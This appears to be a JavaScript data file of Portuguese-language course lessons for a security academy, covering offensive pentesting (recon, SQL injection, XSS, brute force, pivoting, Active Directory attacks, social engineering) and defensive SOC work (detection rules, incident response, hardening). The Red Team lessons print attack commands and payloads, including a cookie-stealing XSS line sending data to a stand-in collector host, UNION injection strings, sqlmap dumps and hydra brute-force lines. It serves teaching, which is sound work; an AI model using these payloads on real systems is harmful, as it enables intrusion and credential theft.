/* ============ ACADEMIA DE SEGURANÇA: RED TEAM & BLUE TEAM ============
   Formação ofensiva e defensiva de nível profissional.
================================================ */

const COURSES_SECURITY = [
{
  id: 'redteam',
  name: 'Red Team — Ataque Ético',
  icon: '🔴',
  tag: 'Ofensiva',
  duration: '240 dias',
  category: 'Segurança',
  desc: 'Pentest profissional: reconhecimento, exploração, escalada, Active Directory e reporting.',
  lessons: [
    {
      id: 'rt-1', title: 'Metodologia de Pentest: o ciclo completo', minutes: 15,
      content: `
<h2>O que é um Red Team de verdade?</h2>
<p>Não é "hackear tudo que piscar". É <strong>simular um adversário real</strong> (com objetivos, táticas e técnicas documentadas) para testar detecções, pessoas e processos — com autorização legal e escopo definido.</p>
<h2>O ciclo de vida (PADILE / Cyber Kill Chain)</h2>
<ol>
<li><strong>Reconhecimento:</strong> coletar informação (OSINT)</li>
<li><strong>Escaneamento:</strong> mapear hosts, portas, serviços</li>
<li><strong>Enumeracão:</strong> versões, usuários, compartilhamentos</li>
<li><strong>Exploração:</strong> obter acesso inicial</li>
<li><strong>Mantenção de acesso:</strong> persistência</li>
<li><strong>Escalada:</strong> privilégios (user → admin)</li>
<li><strong>Movimento lateral:</strong> espalhar pela rede</li>
<li><strong>Exfiltração + Reporting:</strong> documentação e relatório</li>
</ol>
<h2>Frameworks que o mercado usa</h2>
<pre>MITRE ATT&CK  → táticas/techniques reais de atacantes (o dicionário)
PTES          → estrutura de pentest
OWASP WSTG    → específico web
Cyber Kill Chain → fases da cadeia de ataque
Pyramid of Pain → quanto dói mitigar cada indicador</pre>
<h2>Tipos de teste</h2>
<pre>Black box:  zero informação (simula externo puro)
Gray box:   informação parcial (credenciais de usuário comum)
White box:  código/arquitetura completa (auditoria)

Red Team completo: atende TUDO (rede + física + pessoas + engenharia social)</pre>
<h2>Legal e ético (Brasil)</h2>
<ul>
<li>Autorização <strong>por escrito</strong> e escopo assinado é OBRIGATÓRIO.</li>
<li>Lei 13.303/2016 e art. 154 do CP: invadir sistema sem autorização = crime (4 meses a 1 ano + multa, mais se dano).</li>
<li>Testes fora do escopo contratual = você paga o processo, não a empresa.</li>
</ul>
<div class="tip">💡 Certificações do mercado: OSCP (mão na massa, respeitatíssima no mercado), CEH (teórica), CRTO (Red Team técnico), e a trilha gratuita: TryHackMe → HackTheBox → labs próprios.</div>`
    },
    {
      id: 'rt-2', title: 'Reconhecimento e OSINT', minutes: 14,
      content: `
<h2>Reconhecimento passivo (sem tocar o alvo)</h2>
<pre>whois dominio.com          → dono, NS, e-mails
dig dominio.com / nslookup → IPs e registros DNS
theHarvester -d dominio.com -b all → e-mails, subdomínios
subfinder -d dominio.com   → subdomínios (rápido)
shodan.io                  → dispositivos expostos no mundo
crt.sh                     → certificados emitidos (revela subdomínios)
Google dorking:
  site:empresa.com inurl:admin
  site:empresa.com filetype:pdf password</pre>
<h2>Redes sociais (pessoas são o elo fraco)</h2>
<pre>LinkedIn:  estrutura, tecnologia stack, funcionários
GitHub:    código, e-mails, secrets commitados (!)
Instagram: padrões, horários, locais
Have I Been Pwned: e-mails vazados da vítima</pre>
<h2>Reconhecimento ativo</h2>
<pre>nmap -sn 192.168.1.0/24          # hosts vivos
nmap -sS -p- --min-rate 5000 alvo  # todas as portas (TCP SYN)
nmap -sV -sC -p 22,80,443 alvo     # serviços + scripts padrão
nmap --script vuln alvo            # checa vulnerabilidades conhecidas

netdiscover / arp-scan            # rede local
enum4linux alvo                  # SMB/NetBIOS (legado)
smbclient -L //alvo -N           # compartilhamentos abertos</pre>
<h2>Ferramentas essenciais do arsenal</h2>
<pre>Recon:   theHarvester, subfinder, httpx, shodan, amass
Scan:    nmap, masscan (10x mais rápido em grandes faixas)
Web:     ffuf (fuzzing), gobuster (diretórios), nikto
Proxy:   Burp Suite (intercepta/modifica requisições)
Exploit: searchsploit, metasploit-framework</pre>
<h2>Documentando (a parte que separa amador de profissional)</h2>
<ul>
<li>Screenshot TUDO com timestamp</li>
<li>Notas estruturadas: host → serviço → versão → evidência</li>
<li>Relatório final: exec summary (para o CEO) + técnico (para a equipe)</li>
</ul>
<div class="tip">💡 80% de um pentest de sucesso é reconhecimento. Quanto mais informação antes do primeiro pacote malicioso, menor o ruído e maior a taxa de sucesso.</div>`
    },
    {
      id: 'rt-3', title: 'Exploração web: OWASP na prática', minutes: 15,
      content: `
<h2>SQL Injection (exploração real)</h2>
<pre># detectar
alvo.com/produto?id=1'          → erro SQL? vulnerável
alvo.com/produto?id=1 AND 1=1   → normal
alvo.com/produto?id=1 AND 1=2   → vazio? INJETÁVEL!

# extrair dados (UNION)
?id=1 UNION SELECT null,username,password FROM users--

# ferramenta: sqlmap
sqlmap -u "alvo.com/produto?id=1" --batch --dbs
sqlmap -u "..." -D blog --dump   # dumpa a tabela</pre>
<h2>XSS (Cross-Site Scripting)</h2>
<pre># refletido:
alvo.com/busca?q=&lt;script&gt;alert(1)&lt;/script&gt;

# armazenado: injectar payload no campo que SALVA
# (comentário, perfil) que outros usuários renderizam

# roubo de cookie (conceitual):
&lt;script&gt;fetch('https://coletor.com?c='+document.cookie)&lt;/script&gt;

# filter evasion:
&lt;img src=x onerror=alert(1)&gt;
&lt;svg/onload=alert(1)&gt;</pre>
<h2>Força bruta e credenciais</h2>
<pre>hydra -l admin -P rockyou.txt ssh://alvo.com
hydra -L users.txt -P passlist.txt alvo.com http-post-form "/login:user=^USER^&amp;pass=^PASS^:Falhou"

medusa, wfuzz, ffuf para formulários e diretórios:
ffuf -u alvo.com/FUZZ -w diccionário.txt   # fuzz de diretórios</pre>
<h2>Upload malicioso</h2>
<pre>1. Subir shell PHP disfarçada (.php → .phtml → .php5 → .png com Bypass)
2. Verificar Content-Type, extensão, conteúdo (magic bytes)
3. Acessar upload → executar código no servidor</pre>
<h2>Escalada horizontal vs vertical</h2>
<pre>Vertical:  usuário comum → admin (exploit de privilégio)
Horizontal: mesmo nível, acesso a conta de OUTRO usuário (IDOR)</pre>
<h2>IDOR (Insecure Direct Object Reference)</h2>
<pre>GET /api/faturas/1234  → sua fatura
GET /api/faturas/1235  → fatura de OUTRO (se não há checagem de autorização!)
→ teste SEMPRE trocando IDs</pre>
<div class="tip">💡 Burp Suite Repeater é sua bancada: capture, modifique, repita. 90% das web bugs morrem no Repeater antes de você escribir um exploit.</div>`
    },
    {
      id: 'rt-4', title: 'Rede: pivoting, MITM e Active Directory', minutes: 15,
      content: `
<h2>Pivoting: usar uma máquina como ponte</h2>
<p>Cenário: você entrou na rede (DMZ) mas o alvo real está em rede interna, inacessível diretamente.</p>
<pre># SOCKS proxy via SSH na máquina comprometida:
ssh -D 1080 -N user@alvo-publico

# configurar proxychain para rotear ferramentas:
proxychains nmap -sT 10.10.0.0/24
proxychains sqlmap ...

# ou chisel (túnel HTTP):
# atacante: chisel server -p 8000 --reverse
# vítima:   chisel client atacante:8000 R:socks</pre>
<h2>MITM (Man-in-the-Middle)</h2>
<pre>ettercap -T -q -M arp:remote /vítima// /gateway//
responder (Responder.py): envenena respostas NetBIOS/LLMNR/mDNS
→ captura hashes NTLMv2 da rede inteira

defesa que você aprende atacando: SMB assinado, LLMNR/NetBIOS desabilitados</pre>
<h2>Active Directory: o coração corporativo</h2>
<pre>Kerberoasting:
  GetUserSPNs (PowerView) → pede TGS de contas de serviço
  hash crackado offline (hashcat) → senha de serviço → acesso

AS-REP Roasting:
  contas com "Kerberos pre-auth desabilitado" → hash fácil

Pass-the-Hash:
  hash NTLM capturado → autenticar sem precisar da senha

BloodHound:
  mapeia TODO o grafo de confiança do AD
  acha caminhos: usuário comum → admin de domínio em 3 saltos</pre>
<h2>Privilege escalation Linux</h2>
<pre>linpeas.sh / linux-exploit-suggester → enumera tudo
sudo -l                     → binários com sudo?
GTFOBins                    → como abusar de binários permitidos
SUID bit (find / -perm -4000) → executáveis como dono
cron jobs graváveis         → script que root executa
kernel exploits (version -&gt; CVE)</pre>
<h2>Windows</h2>
<pre>winpeas → enumeração completa
Seriviços mal configurados, AlwaysInstallElevated,
GPP passwords (legacy), unattend.xml com creds,
LSASS dump (memória guarda hashes/tokens)</pre>
<div class="tip">💡 AD é onde o Red Team corporativo vive: compromise um usuário → Kerberoasting → serviço → máquina → admin de domínio. BloodHound mostra o caminho; sua execução é o resto.</div>`
    },
    {
      id: 'rt-5', title: 'Engenharia social e pós-exploração', minutes: 13,
      content: `
<h2>Engenharia social: hackear pessoas</h2>
<pre>Phishing direcionado (spear phishing):
  e-mail personalizado com infos reais (OSINT)
  anexo/iframe clonando portal de login corporativo
  GoPhish: framework de simulação profissional

Pretexting:
  ligar "do suporte de TI" pedindo senha
  (NUNCA faça isso fora de teste autorizado!)

Baiting:
  USB "perdido" com malware → curiosidade vence

Quid pro quo:
  troca de favores (acesso em troca de algo)</pre>
<h2>Indicadores de phishing que todo mundo deve saber</h2>
<ul>
<li>Domínio quase igual (empresa@rnicrosoft vs microsoft)</li>
<li>Urgência artificial ("sua conta será suspensa em 24h")</li>
<li>Anexo inesperado (.zip, .iso, .html)</li>
<li>Pede senha/2FA (TI NUNCA pede senha!)</li>
</ul>
<h2>Pós-exploração: o que o atacante real faz</h2>
<pre>Persistência:
  cron, systemd service, startup keys, DLL hijacking
  backdoor no serviço já comprometido

Cobertura:
  limpar event logs (com cuidado — em pentest, documenta!)
  ofuscar payloads

Exfiltração:
  DNS tunneling, HTTPS para cloud do atacante
  em pentest: NUNCA exfiltrar dados reais — só provar acesso</pre>
<h2>Relatório profissional (o entregável real)</h2>
<ol>
<li><strong>Exec summary:</strong> risco geral, impacto de negócio, sem jargão</li>
<li><strong>Vulnerabilidades:</strong> cada uma com CVSS, evidência, passos de reprodução</li>
<li><strong>Remediação:</strong> específica e priorizada (não "conserte tudo")</li>
<li><strong>Anexos:</strong> logs, screenshots, ferramentas usadas</li>
</ol>
<h2>Carreira em segurança ofensiva</h2>
<pre>Entry:    SOC analyst (blue), help desk com curiosidade
Mid:      pentest júnior → Pleno (OSCP abre portas)
Senior:   Red Team lead, bug bounty full-time
Bounty:   HackerOne/Bugcrowd — USD 500 a USD 500k por bug</pre>
<div class="tip">💡 Bug bounty é a faculdade gratuita: estude OWASP, treine em labs (PortSwigger Academy é grátis e excelente), comece em programas educacionais, suba para os de produção. O conhecimento é seu para sempre — e legal quando dentro das regras.</div>`
    }
  ]
},
{
  id: 'blueteam',
  name: 'Blue Team — Defesa e SOC',
  icon: '🔵',
  tag: 'Defesa',
  duration: '240 dias',
  category: 'Segurança',
  desc: 'SOC profissional: detecção, resposta a incidentes, forense, threat hunting e hardening.',
  lessons: [
    {
      id: 'bt-1', title: 'Fundamentos de defesa: SOC e camadas', minutes: 14,
      content: `
<h2>O que é um SOC?</h2>
<p>Security Operations Center: equipe + tecnologia que monitora, detecta e responde a ameaças 24/7. É a linha de defesa organizacional.</p>
<h2>Tiers do SOC</h2>
<pre>Tier 1: triagem — recebe alertas, filtra falsos positivos, escala
Tier 2: investigação — analisa profundo, contains (contém)
Tier 3: hunt + resposta avançada — caça proativamente, forense
Tier 4+: threat intelligence e engenharia de detecção</pre>
<h2>Defense in depth (as camadas)</h2>
<pre>1. Física        → crachás, biometria, cerca
2. Rede          → firewall, IDS/IPS, segmentação
3. Endpoint      → EDR, antivírus, hardening
4. Aplicação     → WAF, secure coding, validação
5. Dados         → criptografia, DLP, backups
6. Identidade    → MFA, PAM, mínimo privilégio
7. Processo      → políticas, treinamento, resposta a incidentes</pre>
<h2>Ferramentas do blue team</h2>
<pre>SIEM:      Splunk, Elastic Security, Wazuh, Sentinel
           (centraliza logs, correlaciona, alerta)
EDR:       CrowdStrike, Defender for Endpoint, Velociraptor
           (comportamento no endpoint, não só assinatura)
NetFlow:  Zeek, suricata (NIDS), arkime
SOAR:      automatização de resposta (playbooks)
Threat intel: MISP, VirusTotal, AlienVault OTX</pre>
<h2>O modelo Cyber Kill Chain defensivo</h2>
<pre>Recon → Weaponization → Delivery → Exploitation
→ Installation → C2 → Actions on Objectives

Defesa em CADA fase: se derrubar uma, a cadeia quebra.
E-mail gateway (delivery), EDR (installation),
bloqueio de C2 (exfiltração)... cada camada compensa.</pre>
<h2>Mitre ATT&CK para defensores</h2>
<p>Cada técnica de ataque tem um ID (T1566 = phishing). Blue teams mapeiam suas defesas contra cada técnica coberta — e medem a cobertura em %.</p>
<div class="tip">💡 Blue team é onde estão 70% dos empregos em segurança. Red Team é glamouroso, mas a empresa contrata quem DETÉM e RESPODE. Estude os dois; escolha sua trincheira.</div>`
    },
    {
      id: 'bt-2', title: 'Logs, detecção e SIEM na prática', minutes: 14,
      content: `
<h2>Logs: a matéria-prima</h2>
<pre>Onde olhar primeiro:
Linux:   /var/log/auth.log (SSH/sudo), syslog, auditd
Windows: Event Viewer → Security (4624 logon, 4625 falha,
         4688 novo processo, 7045 serviço instalado)
Web:     access.log (apache/nginx) — padrões de ataque
Firewall: permit/deny com origem, destino, porta, timestamp
EDR:     linha de comando de cada processo (o ouro)</pre>
<h2>Eventos que TODO analista decora</h2>
<pre>4625 Windows em massa       → brute force
4720 conta criada           → possível backdoor
Logon 3 (type 10 = RDP) de país estranho → conta comprometida?
Processo filho do Word/Excel → macro maliciosa (T1204)
powershell -enc (base64)    → ofuscação clássica
sudo su / chmod 777 fora de hora → privilégio abusivo
Nova regra de firewall       → mudança não autorizada</pre>
<h2>Regras de detecção (exemplos reais)</h2>
<pre># Splunk: 5+ falhas de logon em 5 min
index=windows EventCode=4625
| stats count by user, src_ip
| where count &gt; 5

# many failed logins + one success = provável comprometimento
| transaction user maxspan=10m
| where failed &gt; 3 AND success &gt; 0

# Suricata: signature de scan nmap
alert tcp any any -&gt; any any (msg:"TCP SYN scan";
  flags:S; threshold:count 20; )</pre>
<h2>Triagem: o fluxo Tier 1</h2>
<ol>
<li>O alerta é verdade? (verificar contexto: usuário real, horário, host crítico)</li>
<li>Se falso positivo → documentar E ajustar a regra (melhorar o SIEM)</li>
<li>Se verdadeiro → conter (isolar host, desabilitar conta, bloquear IP)</li>
<li>Escalonar com pacote completo: o quê, quando, evidências, ação tomada</li>
</ol>
<h2>Threat hunting: não esperar o alerta</h2>
<pre>Hipóteses:
"Este endpoint tem comportamento que nunca vi" → buscar
"Beaconing a cada 60s para fora" → análise de NetFlow
"Processos com nome estranho no servidor de SQL" → baseline

Hunt day: 1 dia/semana dedicado a CAÇAR, não a reagir.</pre>
<div class="tip">💡 Detecção boa não é mais regras — é melhor contexto. Alerta sem negócio (quem é o usuário? o que o host faz?) é ruído. O analista sênior é o tradutor entre log e negócio.</div>`
    },
    {
      id: 'bt-3', title: 'Resposta a incidentes e forense', minutes: 14,
      content: `
<h2>NIST: as 6 fases da resposta</h2>
<ol>
<li><strong>Preparação</strong> (antes!): playbooks, contatos, ferramentas, treino</li>
<li><strong>Detecção e análise:</strong> é incidente mesmo? qual escopo?</li>
<li><strong>Contenção:</strong> estancar a sangria (isolar, bloquear, desabilitar)</li>
<li><strong>Erradicação:</strong> remover a causa (malware, conta, vulnerabilidade)</li>
<li><strong>Recuperação:</strong> voltar a operar COM segurança verificada</li>
<li><strong>Lições aprendidas:</strong> post-mortem sem culpa → melhorar processo</li>
</ol>
<h2>Ransomware: o incidente clássico</h2>
<pre>SINAIS: arquivos renomeados (.locked), ransom note,
        criptografia em massa, lentidão antes

CONTENÇÃO IMEDIATA:
1. ISOLAR a máquina VLAN (não desligar! memória preserva evidências)
2. Desabilitar contas comprometidas + reset de credenciais admin
3. Bloquear IOCs (hashes, IPs de C2) no firewall/proxy
4. Verificar backups ANTES de qualquer decisão (são íntegros? offline?)

NUNCA pagar sem entender: não garante recuperação, financia crime.</pre>
<h2>Cadeia de custódia (forense legal)</h2>
<pre>1. Documentar quem, quando, como coletou
2. Hash (SHA256) da imagem de disco o mais rápido possível
3. Trabalhar SEMPRE na cópia, nunca no disco original
4. Registrar cada acesso (quem abriu, quando, por quê)
5. Lacres físicos quando aplicável

Sem cadeia de custódia íntegra → evidência vale nada em tribunal.</pre>
<h2>Ferramentas forense</h2>
<pre>Disco:     dd / FTK Imager / Autopsy (análise)
Memória:   Volatility (processes, conexões, injeções)
Rede:      Zeek logs, Wireshark (PCAP)
Timeline:  plaso/log2timeline (reconstituir sequência)
Windows:   Eric Zimmerman tools (EVTX, MFTECmd)
           shellbags, prefetch, amcache, LNK</pre>
<h2>Volatility: análise de memória</h2>
<pre>vol -f memdump.raw windows.pslist      # processos
vol -f memdump.raw windows.netscan     # conexões ativas
vol -f memdump.raw malfind             injeções suspeitas
vol -f memdump.raw windows.cmdline     linha de comando de cada proc
vol -f memdump.raw windows.hashes      hashes para VirusTotal</pre>
<h2>Post-mortem que funciona</h2>
<ul>
<li>Blameless: o processo falhou, não a pessoa</li>
<li>Timeline completa: primeiro acesso → detecção → contenção → resolução</li>
<li>Métricas: MTTR (tempo para responder), MTTD (tempo para detectar)</li>
<li>Ação: cada lição vira ticket com dono e prazo</li>
</ul>
<div class="tip">💡 A pergunta certa em todo incidente não é "quem errou?" e sim "como nosso sistema permitiu que isso fosse tão rápido/lento/invisível?".</div>`
    },
    {
      id: 'bt-4', title: 'Hardening, zero trust e MFA', minutes: 13,
      content: `
<h2>Hardening: a base chata que salva</h2>
<pre>Linux (CIS Benchmark resumido):
- Desabilitar serviços não usados
- SSH: somente chave, sem senha, sem root login
- Atualizações automáticas de segurança (unattended-upgrades)
- auditd para trilha de auditoria
- Fail2ban para brute force
- Firewall default-deny (só o que precisa, do que precisa)

Windows:
- LAPS para senha local admin única por máquina
- PowerShell constrained language / logging (ScriptBlock)
- Windows Defender Application Control
- Desabilitar SMBv1, WDigest, NTLM onde possível</pre>
<h2>Identidade: o novo perímetro</h2>
<pre>MFA obrigatório em:
- VPN, e-mail (O365), consoles cloud, toda conta privilegiada
- MFA resistente a phishing: FIDO2/YubiKey ou Passkeys
  (SMS e TOTP são phisháveis — push bombing existe!)

PAM (Privileged Access Management):
- credenciais cofre, checkout temporal, sessão gravada
- conta admin NUNCA navega e-mail (separação!)

Mínimo privilégio na prática:
- usuários comuns sem admin local
- grupos: só o necessário, revisão trimestral (access review)</pre>
<h2>Zero Trust: nunca confie, sempre verifique</h2>
<pre>Princípios:
1. Assume brecha (o atacante já está dentro)
2. Verificar cada requisição (não só na borda)
3. Minimizar privilégio e limitar blast radius
4. Coletar telemetry e usar IA/analytics

Na prática:
- microsegmentação (VM/app/banco em zonas separadas)
- acesso condicional (dispositivo gerenciado + local + MFA)
- serviço descobre serviço (mTLS), não "rede interna confiável"</pre>
<h2>Monitoramento de conformidade</h2>
<pre>Lynis (Linux audit) → hardening check automático
OpenSCAP → benchmarks CIS automatizados
Cisoc/CIS Controls → as 18 controles priorizadas
ISO 27001 / SOC 2 → auditorias que o mercado exige</pre>
<h2>Backup: o controle final</h2>
<pre>Regra 3-2-1-1-0:
3 cópias | 2 mídias | 1 offsite | 1 IMUTÁVEL/offline | 0 erros no teste

Backup não testado = backup que não existe.
Restore drill trimestral, senão no dia do ransomware você descobre.</pre>
<div class="tip">💡 Se você lembra só de UMA coisa: MFA em tudo que for crítico + backup imutável testado. Esses dois, sozinhos, eliminam a maioria dos desastres.</div>`
    }
  ]
}
];